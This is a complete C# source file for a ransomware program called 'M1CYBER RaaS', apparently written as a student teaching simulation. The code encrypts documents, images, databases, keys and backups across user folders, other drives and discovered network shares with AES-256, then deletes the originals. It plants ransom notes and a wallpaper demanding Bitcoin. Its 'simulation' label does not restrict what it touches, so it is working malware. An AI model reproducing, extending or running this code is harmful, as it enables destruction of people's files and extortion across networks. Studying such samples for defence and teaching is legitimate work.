using System;
using System.IO;
using System.Text;
using System.Security.Cryptography;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Diagnostics;

namespace M1CYBER_RaaS
{
    class Ransomware
    {
        private const string EXTENSION = ".M1CYBER";
        private const string KEY_FILE = @"C:\Windows\Temp\_key_M1CYBER.dat";
        private const string LOG_FILE = @"C:\Windows\Temp\_log_M1CYBER.json";

        private static readonly HashSet<string> TARGET_EXTENSIONS = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            ".txt", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf",
            ".jpg", ".jpeg", ".png", ".bmp", ".gif", ".tiff", ".ico",
            ".zip", ".rar", ".7z", ".tar", ".gz", ".bz2",
            ".mp3", ".mp4", ".avi", ".mkv", ".mov", ".wmv", ".flv", ".wav",
            ".py", ".js", ".html", ".css", ".java", ".c", ".cpp", ".cs", ".rb", ".php",
            ".ps1", ".bat", ".cmd", ".vbs", ".reg", ".ini", ".cfg", ".log", ".conf", ".xml", ".json",
            ".sqlite", ".db", ".sql", ".mdb", ".accdb",
            ".odt", ".ods", ".odp", ".csv", ".rtf", ".md",
            ".vsdx", ".vsd", ".pub", ".one",
            ".ai", ".psd", ".svg", ".eps",
            ".pst", ".ost", ".msg", ".eml",
            ".key", ".pem", ".ppk", ".ovpn",
            ".bak", ".old", ".tmp",
            ".iso", ".img", ".vhd", ".vhdx",
            ".crt", ".cer", ".pfx", ".p12",
        };

        private static readonly HashSet<string> SYSTEM_PATHS = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            @"C:\Windows\System32",
            @"C:\Windows\SysWOW64",
            @"C:\Windows\Boot",
            @"C:\Windows\System",
            @"C:\Windows\WinSxS",
            @"C:\Windows\servicing",
            @"C:\Windows\SoftwareDistribution",
            @"C:\Windows\Logs",
            @"C:\Program Files",
            @"C:\Program Files (x86)",
            @"C:\$Recycle.Bin",
            @"C:\System Volume Information",
            @"C:\Recovery",
            @"C:\PerfLogs",
        };

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        private static extern int SystemParametersInfo(int uAction, int uParam, string lpvParam, int fuWinIni);

        static void Main(string[] args)
        {
            Console.WriteLine("============================================================");
            Console.WriteLine("  M1CYBER RaaS - Ransomware as a Service");
            Console.WriteLine("  Simulation pedagogique - DIGISEC 2025");
            Console.WriteLine("============================================================");
            Console.WriteLine();

            try
            {
                byte[] key = GenerateKey();
                SaveKey(key);
                Console.WriteLine("[+] AES-256 encryption key generated");

                Console.WriteLine("[*] Scanning for files to encrypt...");
                List<string> targetFiles = GetTargetFiles();

                Console.WriteLine($"[*] Found {targetFiles.Count} files to encrypt");
                Console.WriteLine();

                if (targetFiles.Count == 0)
                {
                    Console.WriteLine("[!] No files found. Check if test documents exist.");
                    Console.WriteLine("[!] Verifying directory access...");
                    VerifyDirectoryAccess();
                    return;
                }

                int encryptedCount = 0;
                int failedCount = 0;
                List<string> encryptedFiles = new List<string>();
                int total = targetFiles.Count;
                int progressStep = Math.Max(1, total / 20);

                for (int i = 0; i < targetFiles.Count; i++)
                {
                    string filepath = targetFiles[i];

                    if ((i % progressStep) == 0)
                    {
                        Console.WriteLine($"  [{i * 100 / total}%] Encrypting file {i + 1}/{total}...");
                    }

                    if (EncryptFile(filepath, key))
                    {
                        encryptedFiles.Add(filepath);
                        encryptedCount++;
                    }
                    else
                    {
                        failedCount++;
                        if (failedCount <= 5)
                            Console.WriteLine($"  [!] Failed: {filepath}");
                    }
                }

                Console.WriteLine();
                Console.WriteLine("============================================================");
                Console.WriteLine($"[+] Files encrypted : {encryptedCount}");
                Console.WriteLine($"[-] Failed          : {failedCount}");
                Console.WriteLine($"[i] Extension        : {EXTENSION}");
                Console.WriteLine("============================================================");

                SaveLog(encryptedFiles, encryptedCount, failedCount);

                SetWallpaper();
                CreateRansomNote();

                Console.WriteLine();
                Console.WriteLine("[+] Wallpaper changed");
                Console.WriteLine("[+] Ransom note on Desktop");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[!] Critical error: {ex.Message}");
                Console.WriteLine($"[!] Stack: {ex.StackTrace}");
            }
        }

        static void VerifyDirectoryAccess()
        {
            string[] testDirs = {
                Environment.GetFolderPath(Environment.SpecialFolder.UserProfile),
                Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
                Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
            };

            foreach (string dir in testDirs)
            {
                try
                {
                    string[] files = Directory.GetFiles(dir, "*", SearchOption.TopDirectoryOnly);
                    Console.WriteLine($"  [+] Readable: {dir} ({files.Length} files in root)");
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"  [-] Cannot read: {dir} ({ex.Message})");
                }
            }
        }

        static byte[] GenerateKey()
        {
            using (var rng = new RNGCryptoServiceProvider())
            {
                byte[] key = new byte[32];
                rng.GetBytes(key);
                return key;
            }
        }

        static void SaveKey(byte[] key)
        {
            string encoded = Convert.ToBase64String(key);
            File.WriteAllText(KEY_FILE, encoded);
        }

        static bool EncryptFile(string filepath, byte[] key)
        {
            try
            {
                FileInfo fi = new FileInfo(filepath);
                if (fi.Length > 50 * 1024 * 1024)
                    return false;

                byte[] plaintext;
                using (FileStream fs = new FileStream(filepath, FileMode.Open, FileAccess.Read, FileShare.Read))
                {
                    plaintext = new byte[fs.Length];
                    fs.Read(plaintext, 0, plaintext.Length);
                }

                using (Aes aes = Aes.Create())
                {
                    aes.Key = key;
                    aes.Mode = CipherMode.CBC;
                    aes.Padding = PaddingMode.PKCS7;
                    aes.GenerateIV();

                    using (ICryptoTransform encryptor = aes.CreateEncryptor())
                    using (MemoryStream ms = new MemoryStream())
                    {
                        ms.Write(aes.IV, 0, 16);

                        using (CryptoStream cs = new CryptoStream(ms, encryptor, CryptoStreamMode.Write))
                        {
                            cs.Write(plaintext, 0, plaintext.Length);
                            cs.FlushFinalBlock();
                        }

                        byte[] ciphertext = ms.ToArray();
                        string encryptedPath = filepath + EXTENSION;
                        File.WriteAllBytes(encryptedPath, ciphertext);
                    }
                }

                File.Delete(filepath);
                return true;
            }
            catch
            {
                return false;
            }
        }

        static bool IsSystemPath(string fullPath)
        {
            foreach (string sysPath in SYSTEM_PATHS)
            {
                if (fullPath.StartsWith(sysPath, StringComparison.OrdinalIgnoreCase))
                    return true;
            }
            return false;
        }

        static void CollectFilesRecursively(string directory, List<string> targets, int depth)
        {
            if (depth > 10)
                return;

            if (IsSystemPath(directory))
                return;

            string dirName = Path.GetFileName(directory);
            if (string.IsNullOrEmpty(dirName))
                return;

            try
            {
                foreach (string file in Directory.GetFiles(directory))
                {
                    try
                    {
                        string ext = Path.GetExtension(file);
                        string filename = Path.GetFileName(file);

                        if (filename.EndsWith(EXTENSION, StringComparison.OrdinalIgnoreCase))
                            continue;

                        if (TARGET_EXTENSIONS.Contains(ext))
                        {
                            targets.Add(file);
                        }
                    }
                    catch { }
                }
            }
            catch (UnauthorizedAccessException) { return; }
            catch (IOException) { return; }

            try
            {
                foreach (string subDir in Directory.GetDirectories(directory))
                {
                    try
                    {
                        string name = Path.GetFileName(subDir);
                        if (name == null) continue;

                        if (name.StartsWith(".")) continue;
                        if (name == "node_modules") continue;
                        if (name == ".git") continue;
                        if (name == "__pycache__") continue;

                        CollectFilesRecursively(subDir, targets, depth + 1);
                    }
                    catch { }
                }
            }
            catch (UnauthorizedAccessException) { }
            catch (IOException) { }
        }

        static List<string> GetTargetFiles()
        {
            List<string> targets = new List<string>();
            string userProfile = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);

            string[] userDirs = {
                Environment.GetFolderPath(Environment.SpecialFolder.Desktop),
                Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments),
                Path.Combine(userProfile, "Downloads"),
                Path.Combine(userProfile, "Pictures"),
                Path.Combine(userProfile, "Videos"),
                Path.Combine(userProfile, "Music"),
                Path.Combine(userProfile, "Favorites"),
                Path.Combine(userProfile, "OneDrive"),
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                Environment.GetFolderPath(Environment.SpecialFolder.Favorites),
                Path.Combine(userProfile, "Contacts"),
                Path.Combine(userProfile, "Links"),
                Path.Combine(userProfile, "Saved Games"),
                Path.Combine(userProfile, "Searches"),
            };

            Console.WriteLine("[*] Scanning user profile directories...");
            foreach (string dir in userDirs)
            {
                if (Directory.Exists(dir) && !IsSystemPath(dir))
                {
                    Console.WriteLine($"  [+] Scanning: {dir}");
                    CollectFilesRecursively(dir, targets, 0);
                }
            }

            Console.WriteLine("[*] Scanning network shares and mapped drives...");
            foreach (string drive in Directory.GetLogicalDrives())
            {
                try
                {
                    DriveInfo di = new DriveInfo(drive);
                    if (!di.IsReady) continue;

                    string driveRoot = drive;
                    if (driveRoot.Equals("C:\\", StringComparison.OrdinalIgnoreCase)) continue;

                    if (di.DriveType == DriveType.Network)
                    {
                        Console.WriteLine($"  [+] Scanning network drive: {driveRoot} ({di.VolumeLabel})");
                        CollectFilesRecursively(driveRoot, targets, 0);
                    }
                    else if (di.DriveType == DriveType.Fixed)
                    {
                        Console.WriteLine($"  [+] Scanning fixed drive: {driveRoot}");
                        CollectFilesRecursively(driveRoot, targets, 0);
                    }
                }
                catch { }
            }

            Console.WriteLine("[*] Enumerating network shares...");
            List<string> discoveredShares = DiscoverNetworkShares();
            foreach (string share in discoveredShares)
            {
                if (!string.IsNullOrEmpty(share) && !IsSystemPath(share) && !share.StartsWith(@"C:\Windows", StringComparison.OrdinalIgnoreCase))
                {
                    Console.WriteLine($"  [+] Scanning share: {share}");
                    CollectFilesRecursively(share, targets, 0);
                }
            }

            return targets;
        }

        static List<string> DiscoverNetworkShares()
        {
            List<string> shares = new List<string>();
            try
            {
                string output = RunCmd("net view");
                var hostnames = new List<string>();

                foreach (string line in output.Split(new char[] { '\n' }))
                {
                    string trimmed = line.Trim();
                    if (trimmed.StartsWith("\\\\"))
                    {
                        hostnames.Add(trimmed);
                    }
                }

                foreach (string host in hostnames)
                {
                    try
                    {
                        string shareList = RunCmd($"net view {host}");
                        foreach (string line in shareList.Split(new char[] { '\n' }))
                        {
                            string trimmed = line.Trim();
                            if (trimmed.Contains("Disque") || trimmed.Contains("Disk"))
                            {
                                string[] parts = FilterEmpty(trimmed.Split(new char[] { ' ' }));
                                if (parts.Length >= 1)
                                {
                                    string shareName = parts[0];
                                    string sharePath = host + "\\" + shareName;
                                    shares.Add(sharePath);
                                }
                            }
                        }
                    }
                    catch { }
                }

                if (shares.Count == 0)
                {
                    string netShare = RunCmd("net share");
                    foreach (string line in netShare.Split(new char[] { '\n' }))
                    {
                        string trimmed = line.Trim();
                        if (trimmed.Length > 2 && !trimmed.StartsWith("Share name") && !trimmed.StartsWith("---"))
                        {
                            string[] parts = FilterEmpty(trimmed.Split(new char[] { ' ' }));
                            if (parts.Length >= 2)
                            {
                                string sharePath = parts[parts.Length - 1];
                                if (sharePath.Contains(":"))
                                {
                                    shares.Add(sharePath);
                                }
                            }
                        }
                    }
                }
            }
            catch { }
            return shares;
        }

        static string[] FilterEmpty(string[] input)
        {
            int count = 0;
            for (int i = 0; i < input.Length; i++)
                if (!string.IsNullOrEmpty(input[i])) count++;

            string[] result = new string[count];
            int idx = 0;
            for (int i = 0; i < input.Length; i++)
                if (!string.IsNullOrEmpty(input[i])) result[idx++] = input[i];

            return result;
        }

        static string RunCmd(string command)
        {
            try
            {
                using (Process p = new Process())
                {
                    p.StartInfo.FileName = "cmd.exe";
                    p.StartInfo.Arguments = $"/c {command}";
                    p.StartInfo.RedirectStandardOutput = true;
                    p.StartInfo.UseShellExecute = false;
                    p.StartInfo.CreateNoWindow = true;
                    p.Start();
                    string output = p.StandardOutput.ReadToEnd();
                    p.WaitForExit(10000);
                    return output;
                }
            }
            catch { return ""; }
        }

        static void SaveLog(List<string> files, int encrypted, int failed)
        {
            try
            {
                StringBuilder sb = new StringBuilder();
                sb.AppendLine("{");
                sb.AppendLine($"  \"encrypted_count\": {encrypted},");
                sb.AppendLine($"  \"failed_count\": {failed},");
                sb.Append("  \"files\": [");

                int maxLog = Math.Min(files.Count, 200);
                for (int i = 0; i < maxLog; i++)
                {
                    sb.Append($"    \"{files[i].Replace("\\", "\\\\")}\"");
                    if (i < maxLog - 1) sb.Append(",");
                    sb.AppendLine();
                }

                if (files.Count > 200)
                    sb.AppendLine($"    \"... and {files.Count - 200} more files\"");

                sb.AppendLine("  ]");
                sb.AppendLine("}");

                File.WriteAllText(LOG_FILE, sb.ToString());
            }
            catch { }
        }

        static void SetWallpaper()
        {
            string wallpaperPath = CreateRansomWallpaper();
            if (wallpaperPath == null) return;

            Console.WriteLine("[*] Setting wallpaper via multiple methods...");
            try { SystemParametersInfo(0x0014, 0, wallpaperPath, 0x01 | 0x02); Console.WriteLine("  [+] SetWallpaper OK"); }
            catch { Console.WriteLine("  [!] SetWallpaper failed"); }

            try
            {
                RunCmd($"reg add \"HKCU\\Control Panel\\Desktop\" /v Wallpaper /t REG_SZ /d \"{wallpaperPath}\" /f");
                RunCmd("reg add \"HKCU\\Control Panel\\Desktop\" /v WallpaperStyle /t REG_SZ /d \"2\" /f");
                RunCmd("%SystemRoot%\\System32\\RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters");
                Console.WriteLine("  [+] Registry wallpaper set");
            }
            catch { }

            try
            {
                string[] userDirs = Directory.GetDirectories(@"C:\Users");
                foreach (string userDir in userDirs)
                {
                    string name = Path.GetFileName(userDir);
                    if (name == "Public" || name == "Default" || name == "All Users") continue;
                    string dest = Path.Combine(userDir, @"AppData\Roaming\Microsoft\Windows\Themes\TranscodedWallpaper");
                    try { Directory.CreateDirectory(Path.GetDirectoryName(dest)); File.Copy(wallpaperPath, dest, true); }
                    catch { }
                }
                Console.WriteLine("  [+] TranscodedWallpaper injected");
            }
            catch { }
        }

        static string CreateRansomWallpaper()
        {
            try
            {
                string wallpaperPath = @"C:\Windows\Temp\ransom_wallpaper.bmp";

                using (System.Drawing.Bitmap bmp = new System.Drawing.Bitmap(1920, 1080))
                using (System.Drawing.Graphics g = System.Drawing.Graphics.FromImage(bmp))
                {
                    g.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.HighQualityBicubic;
                    g.SmoothingMode = System.Drawing.Drawing2D.SmoothingMode.AntiAlias;
                    g.Clear(System.Drawing.Color.DarkRed);

                    using (System.Drawing.Font fontLarge = new System.Drawing.Font("Impact", 72))
                    using (System.Drawing.Font fontMedium = new System.Drawing.Font("Arial", 36))
                    using (System.Drawing.Font fontSmall = new System.Drawing.Font("Arial", 20))
                    using (System.Drawing.StringFormat sf = new System.Drawing.StringFormat())
                    {
                        sf.Alignment = System.Drawing.StringAlignment.Center;
                        sf.LineAlignment = System.Drawing.StringAlignment.Center;

                        string title = "VOS FICHIERS ONT ETE CHIFFRES";
                        g.DrawString(title, fontLarge, System.Drawing.Brushes.White,
                            new System.Drawing.RectangleF(0, 120, 1920, 120), sf);

                        string[] lines = new string[]
                        {
                            "",
                            "RANCON : 67 420 EUR en Bitcoin",
                            "",
                            "Vous avez 72 heures pour effectuer le paiement",
                            "Passe ce delai, la cle de dechiffrement sera detruite",
                            "",
                            "Contact : m1cyber-ransom@proton.me",
                            "",
                            "ID VICTIME : " + Environment.MachineName,
                            "",
                            "",
                            "PROJET PEDAGOGIQUE M1 CYBER - DIGISEC 2025",
                            "CETTE ATTAQUE EST UNE SIMULATION"
                        };

                        int y = 300;
                        foreach (string line in lines)
                        {
                            System.Drawing.Font f = (line.Contains("RANCON") || line.Contains("VOS")) ? fontMedium : fontSmall;
                            System.Drawing.Brush brush = line.Contains("RANCON") ? System.Drawing.Brushes.White : System.Drawing.Brushes.LightCoral;

                            if (!string.IsNullOrEmpty(line))
                            {
                                g.DrawString(line, f, brush,
                                    new System.Drawing.RectangleF(0, y, 1920, 50), sf);
                            }
                            y += 55;
                        }
                    }

                    bmp.Save(wallpaperPath, System.Drawing.Imaging.ImageFormat.Bmp);
                }

                return wallpaperPath;
            }
            catch (Exception ex)
            {
                Console.WriteLine($"  [!] Wallpaper creation failed: {ex.Message}");
                return null;
            }
        }

        static void CreateRansomNote()
        {
            string note = @"
======================================================
          VOS FICHIERS ONT ETE CHIFFRES
======================================================

Tous vos fichiers importants ont ete chiffres avec
l'algorithme AES-256. Sans la cle de dechiffrement,
aucune recovery n'est possible.

MONTANT DE LA RANCON : 67 420 EUR en Bitcoin
Delai : 72 heures

Contact : m1cyber-ransom@proton.me
ID VICTIME : " + Environment.MachineName + @"

PROJET PEDAGOGIQUE M1 CYBER - DIGISEC 2025
CETTE ATTAQUE EST UNE SIMULATION
======================================================
";

            Console.WriteLine("[*] Writing ransom note to multiple locations...");
            List<string> paths = new List<string>();
            try { paths.Add(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Desktop), "LISEZ_MOI.txt")); } catch { }
            paths.Add(@"C:\Users\Public\Desktop\LISEZ_MOI.txt");
            paths.Add(@"C:\Users\Public\Documents\LISEZ_MOI.txt");

            try
            {
                foreach (string userDir in Directory.GetDirectories(@"C:\Users"))
                {
                    string name = Path.GetFileName(userDir);
                    if (name == "Public" || name == "Default" || name == "All Users") continue;
                    paths.Add(Path.Combine(userDir, "Desktop", "LISEZ_MOI.txt"));
                    paths.Add(Path.Combine(userDir, "Documents", "LISEZ_MOI.txt"));
                }
            }
            catch { }

            int written = 0;
            foreach (string path in paths)
            {
                try
                {
                    string dir = Path.GetDirectoryName(path);
                    if (!Directory.Exists(dir)) continue;
                    File.WriteAllText(path, note, Encoding.UTF8);
                    Console.WriteLine($"  [+] {path}");
                    written++;
                }
                catch { }
            }
            Console.WriteLine($"  [+] Written to {written} locations");
        }
    }
}
